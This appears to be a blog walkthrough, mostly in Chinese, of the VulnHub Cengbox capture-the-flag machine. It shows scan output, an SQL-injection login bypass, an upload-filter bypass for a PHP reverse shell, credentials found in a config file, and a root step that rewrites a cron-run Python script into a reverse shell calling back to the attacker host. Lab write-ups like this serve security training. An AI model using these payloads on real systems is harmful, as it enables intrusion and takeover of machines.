---
date: 2023-07-24T21:53:14+08:00
title : 'VulnHub-Cengbox'
categories:
  - Target Machine
tags:
  - vulnhub
---

```text
# Nmap 7.93 scan initiated Mon Jul 24 07:02:11 2023 as: nmap -sT -sC -O -A -sV -p22,25,80,110,143 -o nmap_detail.txt 192.168.56.101
Nmap scan report for 192.168.56.101
Host is up (0.00064s latency).

PORT    STATE  SERVICE VERSION
22/tcp  open   ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.8 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 a9cc28f38cf50e3f5aed13f3ad53139b (RSA)
|   256 f73aa3ffa1f7e51b1e6f585fc702559b (ECDSA)
|_  256 f0dd2e1d3d0ae8c15f527c552cdc1eef (ED25519)
80/tcp  open   http    Apache httpd 2.4.18 ((Ubuntu))
|_http-title: CEng Company
|_http-server-header: Apache/2.4.18 (Ubuntu)
MAC Address: 08:00:27:BA:33:6B (Oracle VirtualBox virtual NIC)
Device type: general purpose
Running: Linux 3.X|4.X
OS CPE: cpe:/o:linux:linux_kernel:3 cpe:/o:linux:linux_kernel:4
OS details: Linux 3.2 - 4.9
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

gobuster dir -u http://192.168.56.101/ -w /usr/share/wordlists/dirb/big.txt -x zip,html,txt,php
/.htaccess.zip        (Status: 403) [Size: 279]
/.htaccess            (Status: 403) [Size: 279]
/.htaccess.txt        (Status: 403) [Size: 279]
/.htaccess.html       (Status: 403) [Size: 279]
/.htaccess.php        (Status: 403) [Size: 279]
/.htpasswd            (Status: 403) [Size: 279]
/.htpasswd.txt        (Status: 403) [Size: 279]
/.htpasswd.html       (Status: 403) [Size: 279]
/.htpasswd.zip        (Status: 403) [Size: 279]
/.htpasswd.php        (Status: 403) [Size: 279]
/css                  (Status: 301) [Size: 314] [--> http://192.168.56.101/css/]
/img                  (Status: 301) [Size: 314] [--> http://192.168.56.101/img/]
/index.php            (Status: 200) [Size: 5812]
/js                   (Status: 301) [Size: 313] [--> http://192.168.56.101/js/]
/masteradmin          (Status: 301) [Size: 322] [--> http://192.168.56.101/masteradmin/]
/server-status        (Status: 403) [Size: 279]
/uploads              (Status: 301) [Size: 318] [--> http://192.168.56.101/uploads/]
/vendor               (Status: 301) [Size: 317] [--> http://192.168.56.101/vendor/]

$ gobuster dir -u http://192.168.56.101/masteradmin -w /usr/share/wordlists/dirb/big.txt -x zip,html,txt,php
/.htaccess            (Status: 403) [Size: 279]
/.htpasswd            (Status: 403) [Size: 279]
/.htpasswd.html       (Status: 403) [Size: 279]
/.htpasswd.zip        (Status: 403) [Size: 279]
/.htaccess.txt        (Status: 403) [Size: 279]
/.htaccess.php        (Status: 403) [Size: 279]
/.htpasswd.php        (Status: 403) [Size: 279]
/.htaccess.zip        (Status: 403) [Size: 279]
/.htpasswd.txt        (Status: 403) [Size: 279]
/.htaccess.html       (Status: 403) [Size: 279]
/css                  (Status: 301) [Size: 326] [--> http://192.168.56.101/masteradmin/css/]
/db.php               (Status: 200) [Size: 0]
/fonts                (Status: 301) [Size: 328] [--> http://192.168.56.101/masteradmin/fonts/]
/images               (Status: 301) [Size: 329] [--> http://192.168.56.101/masteradmin/images/]
/js                   (Status: 301) [Size: 325] [--> http://192.168.56.101/masteradmin/js/]
/login.php            (Status: 200) [Size: 5137]
/upload.php           (Status: 200) [Size: 1440]
/vendor               (Status: 301) [Size: 329] [--> http://192.168.56.101/masteradmin/vendor/]

username: ' or 1 = 1 --'
password:' or 1 = 1 --'
```

sql注入成功登陆

上传reverse_shell.php，提示只能上传.ceng文件

直接将reverse_shell.php 改名为 reverse_shell.php.ceng 并尝试上传

成功上传

建立nc 监听

打开http://192.168.56.101/uploads/reverse_shell.php.ceng

成功推回www-data的初始shell

linpeas.sh无果

pspy64检测到自动任务/opt/md5check.py

```text
www-data@cengbox:/$ ls -l /home
cengover/

www-data@cengbox:/$ ls -liahR /var/www/html
-rw-r--r--  1 www-data www-data  311 Apr 27  2020 db.php

www-data@cengbox:/var/www/html$ cat db.php
<?php
$serverName = "localhost";
$username = "root";
$password = "SuperS3cR3TPassw0rd1!";
$dbName = "cengbox";
//Create Connection
$conn = new mysqli($serverName, $username, $password,$dbName);

//Check Connection
if($conn->connect_error){
        die("Connection Failed: ".$conn->connect_error);
} else { }
?>

www-data@cengbox:/var/www/html$ python3 -c 'import pty;pty.spawn("/bin/bash")'

www-data@cengbox:/var/www/html$ mysql -uroot
password:SuperS3cR3TPassw0rd1!
```

登录成功！

```text
>show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| cengbox            |
| mysql              |
| performance_schema |
| sys                |
+--------------------+

>show tables
    -> ;
;
+-------------------+
| Tables_in_cengbox |
+-------------------+
| admin             |
+-------------------+
1 row in set (0.00 sec)

>select * from admin;
+----+-------------+---------------+
| id | username    | password      |
+----+-------------+---------------+
|  1 | masteradmin | C3ng0v3R00T1! |
+----+-------------+---------------+

www-data@cengbox:/var/www/html$ su cengover
password:C3ng0v3R00T1!
```

成功登录！

通过ssh登录靶机的cengover账户

```text
cengover@cengbox:~$ vim /opt/md5check.py
```

修改为：

```text
import socket
import os
import pty

time = datetime.datetime.now()
s=socket.socket(socket.AF_INET,socket.SOCK_STREAM)
s.connect(("192.168.56.102",8888))
os.dup2(s.fileno(),0)
os.dup2(s.fileno(),1)
os.dup2(s.fileno(),2)
pty.spawn("/bin/sh")
```

nc监听

成功获得root权限shell

```text
root@cengbox:~$ cat root.txt
 / ____|  ____|           |  _ \
| |    | |__   _ __   __ _| |_) | _____  __
| |    |  __| | '_ \ / _` |  _ < / _ \ \/ /
| |____| |____| | | | (_| | |_) | (_) >  <
 \_____|______|_| |_|\__, |____/ \___/_/\_\
                      __/ |
                     |___/

Congrats. Hope you enjoyed it and you can contact me on Twitter @arslanblcn_

a51e522b22a439b8e1b22d84f71cf0f2
```

原页链接（显示文字与地址不同）

```text
http://192.168.56.101/masteradmin%20-w%20/usr/share/wordlists/dirb/big.txt
```
